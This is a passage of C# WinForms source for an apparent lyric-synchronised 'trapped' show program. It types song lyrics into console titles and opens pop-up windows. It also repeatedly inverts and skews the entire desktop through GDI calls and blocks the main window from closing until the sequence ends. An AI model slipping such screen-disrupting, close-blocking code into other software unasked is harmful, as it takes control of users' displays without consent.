                    foreach (GatewayIPAddressInformation gateway in ni.GetIPProperties().GatewayAddresses)
                    {
                        if (gateway.Address.AddressFamily == AddressFamily.InterNetwork)
                        {
                            return gateway.Address.ToString();
                        }
                    }
                }
            }
            catch (Exception exception)
            {
                Debug.WriteLine("Unable to get default gateway: " + exception.Message);
            }
            return null;
        }

        private void CloseExecutionCommandPrompt()
        {
            try
            {
                if (executionCommandProcess != null && !executionCommandProcess.HasExited)
                {
                    executionCommandProcess.CloseMainWindow();
                }
            }
            catch (InvalidOperationException)
            {
            }
        }

        private async void TypeExecutionCommandTitle(int lineStartMs)
        {
            LyricLine line = lyrics.OrderBy(item => Math.Abs(item.StartMs - lineStartMs)).FirstOrDefault();
            if (line == null)
            {
                return;
            }

            int typingVersion = ++commandTitleTypingVersion;
            IntPtr commandWindow = await GetExecutionCommandWindowHandle();
            if (commandWindow == IntPtr.Zero || typingVersion != commandTitleTypingVersion)
            {
                return;
            }

            string title = string.Empty;
            SetWindowText(commandWindow, title);
            foreach (LyricWord word in line.Words)
            {
                if (word.Text.Length == 0)
                {
                    continue;
                }

                for (int characterIndex = 0; characterIndex < word.Text.Length; characterIndex++)
                {
                    int characterOffsetMs = word.DurationMs == 0
                        ? 0
                        : word.DurationMs * characterIndex / word.Text.Length;
                    int characterTimeMs = word.StartMs + LyricsOffsetMs + characterOffsetMs;
                    int delayMs = characterTimeMs - (int)stopwatch.Elapsed.TotalMilliseconds;
                    if (delayMs > 0)
                    {
                        await Task.Delay(delayMs);
                    }

                    if (typingVersion != commandTitleTypingVersion || !IsWindow(commandWindow))
                    {
                        return;
                    }

                    title += word.Text[characterIndex];
                    SetWindowText(commandWindow, title);
                }
            }
        }

        private async Task<IntPtr> GetExecutionCommandWindowHandle()
        {
            for (int attempt = 0; attempt < 40; attempt++)
            {
                try
                {
                    if (executionCommandProcess == null || executionCommandProcess.HasExited)
                    {
                        return IntPtr.Zero;
                    }

                    executionCommandProcess.Refresh();
                    if (executionCommandProcess.MainWindowHandle != IntPtr.Zero)
                    {
                        return executionCommandProcess.MainWindowHandle;
                    }
                }
                catch (InvalidOperationException)
                {
                    return IntPtr.Zero;
                }

                await Task.Delay(50);
            }

            return IntPtr.Zero;
        }

        private void execute_3()
        {
            richTextBox1.ForeColor = Color.Red;
            Print_Lyrics("So dizzy so dizzy\n", 49.68, 51.45);
        }
        private async void execute_4()
        {
            Print_Lyrics("So deeply so deeply\n", 57.06, 59.13);
            await Task.Delay(200);
            richTextBox1.ForeColor = Color.DarkGreen;
        }
        private void execute_5()
        {
            CloseNotepad();
            new Chooser().Show();
        }
        public void start_execution()
        {
            audioPlayer.Play();
            stopwatch.Restart(); // 启动Stopwatch
            timer1.Start(); // 启动计时器
        }

        private void execute_6()
        {
            richTextBox1.Text = "";
            Print_Lyrics("If I can\n", 103.50, 104.52);
        }

        private void execute_7()
        {
            richTextBox1.Text = "";
            activeConsoleLyric = null;
            consoleLyricsQueue.Clear();
            StartLyrics(LyricsTarget.Console, 117510);
        }

        private void execute_8()
        {
            richTextBox1.Text = "";
            activeConsoleLyric = null;
            consoleLyricsQueue.Clear();
            StartLyrics(LyricsTarget.Console, 162780);
        }

        private void execute_9()
        {
            richTextBox1.Text = "";
            richTextBox1.ForeColor = Color.HotPink;
            activeConsoleLyric = null;
            consoleLyricsQueue.Clear();
            StartLyrics(LyricsTarget.Console, 177360);
            new LoveQuiz().Show();
        }

        private void StartTrappedEffect()
        {
            trappedProcess = Process.Start(new ProcessStartInfo
            {
                FileName = Application.ExecutablePath,
                Arguments = "--trapped",
                UseShellExecute = false
            });

            StartTrappedScreenEffect();
        }

        private async void StartTrappedScreenEffect()
        {
            int effectVersion = ++trappedScreenEffectVersion;
            while (!IsDisposed && effectVersion == trappedScreenEffectVersion
                && stopwatch.ElapsedMilliseconds < 193380)
            {
                InvertDesktop();
                SkewDesktop();
                await Task.Delay(500);
            }
        }

        private void StopTrappedScreenEffect()
        {
            trappedScreenEffectVersion++;
            RedrawDesktop();
        }

        private void SkewDesktop()
        {
            IntPtr desktopDc = GetDC(IntPtr.Zero);
            if (desktopDc == IntPtr.Zero)
            {
                return;
            }

            try
            {
                int screenWidth = GetDeviceCaps(desktopDc, DESKTOPHORZRES);
                int screenHeight = GetDeviceCaps(desktopDc, DESKTOPVERTRES);
                POINT[] destinationPoints =
                {
                    new POINT { X = 35, Y = 25 },
                    new POINT { X = screenWidth - 35, Y = 5 },
                    new POINT { X = 5, Y = screenHeight - 25 }
                };
                PlgBlt(desktopDc,
                    destinationPoints,
                    desktopDc,
                    0,
                    0,
                    screenWidth,
                    screenHeight,
                    IntPtr.Zero,
                    0,
                    0);
            }
            finally
            {
                ReleaseDC(IntPtr.Zero, desktopDc);
            }
        }

        private async void FreezeAndCloseTrappedWindow()
        {
            bool wasSignalled = await Task.Run(() =>
            {
                try
                {
                    using (NamedPipeClientStream client = new NamedPipeClientStream(".", TrappedPipeName, PipeDirection.InOut))
                    {
                        client.Connect(1000);
                        client.WriteByte(1);
                        client.Flush();
                        return client.ReadByte() == 1;
                    }
                }
                catch (Exception exception)
                {
                    Debug.WriteLine("Unable to signal trapped mode: " + exception.Message);
                    return false;
                }
            });

            if (!wasSignalled)
            {
                return;
            }

            await Task.Delay(100);
            try
            {
                if (trappedProcess != null && !trappedProcess.HasExited)
                {
                    trappedProcess.Refresh();
                    if (trappedProcess.MainWindowHandle != IntPtr.Zero)
                    {
                        PostMessage(trappedProcess.MainWindowHandle, WM_CLOSE, IntPtr.Zero, IntPtr.Zero);
                    }
                }
            }
            catch (InvalidOperationException)
            {
            }
        }

        public Form1() : this(false)
        {
        }

        public Form1(bool AgreeDistructive)
        {
            agreeDistructive = AgreeDistructive;
            InitializeComponent();
            // 兼容Win 10以下抗锯齿，避免出现文字彩边
            richTextBox1.UseSelfDrawing = IsPreWindows10();
        }

        private static bool IsPreWindows10()
        {
            RTL_OSVERSIONINFOEX versionInfo = new RTL_OSVERSIONINFOEX
            {
                dwOSVersionInfoSize = (uint)Marshal.SizeOf(typeof(RTL_OSVERSIONINFOEX))
            };

            return RtlGetVersion(ref versionInfo) == 0 && versionInfo.dwMajorVersion < 10;
        }

        protected override void OnClosing(CancelEventArgs e)
        {
            if (!isExiting)
            {
                e.Cancel = true;
            }
            base.OnClosing(e);
        }
        

        private async void Form1_Load(object sender, EventArgs e)
        {
            Form1.AgreeDistructive = agreeDistructive;
            try
            {
                LoadLyricsAndTimeline();
            }
            catch (Exception exception)
            {
                MessageBox.Show("歌词或时间轴加载失败：" + exception.Message);
                Close();
                return;
            }

            // 开头视觉效果
            richTextBox1.Text = "";
            richTextBox1.Text += "System loading...\n";
            BeginStartupPreload();
            await Task.Delay(500);
            richTextBox1.Text += "Power On Self Test\n";
            await Task.Delay(500);
            richTextBox1.Text += "√ OK!\n";
            await Task.Delay(500);
            richTextBox1.Text += "Load Kernel\n";
            await Task.Delay(500);
            richTextBox1.Text += "Check File System\n";
            await Task.Delay(500);
            richTextBox1.Text = "";
            start_execution(); // 播放音频并开始执行后续效果
        }

        private void timer1_Tick(object sender, EventArgs e)
        {
            int elapsedMilliseconds = (int)stopwatch.Elapsed.TotalMilliseconds;

            UpdateNotepadBlink(elapsedMilliseconds);

            while (nextTriggerIndex < timeline.Count && elapsedMilliseconds >= GetTimelineTriggerMs(timeline[nextTriggerIndex]))
            {
                TriggerTimelineEvent(timeline[nextTriggerIndex]);
                nextTriggerIndex++;
            }

            UpdateLyrics(elapsedMilliseconds);

            if (nextTriggerIndex >= timeline.Count && activeConsoleLyric == null && activeNotepadLyric == null
                && consoleLyricsQueue.Count == 0 && notepadLyricsQueue.Count == 0)
            {
                timer1.Stop();
                stopwatch.Stop();
                if (agreeDistructive && !isExiting)
                {
                    isExiting = true;
                    Task.Delay(2000).ContinueWith(_ =>
                    {
                        if (IsHandleCreated)
                        {
                            BeginInvoke((Action)(() => Application.Exit()));
                        }
                        else
                        {
                            Application.Exit();
                        }
                    });
                }
            }
        }

        private void richTextBox1_TextChanged(object sender, EventArgs e)
        {

        }
    }
}
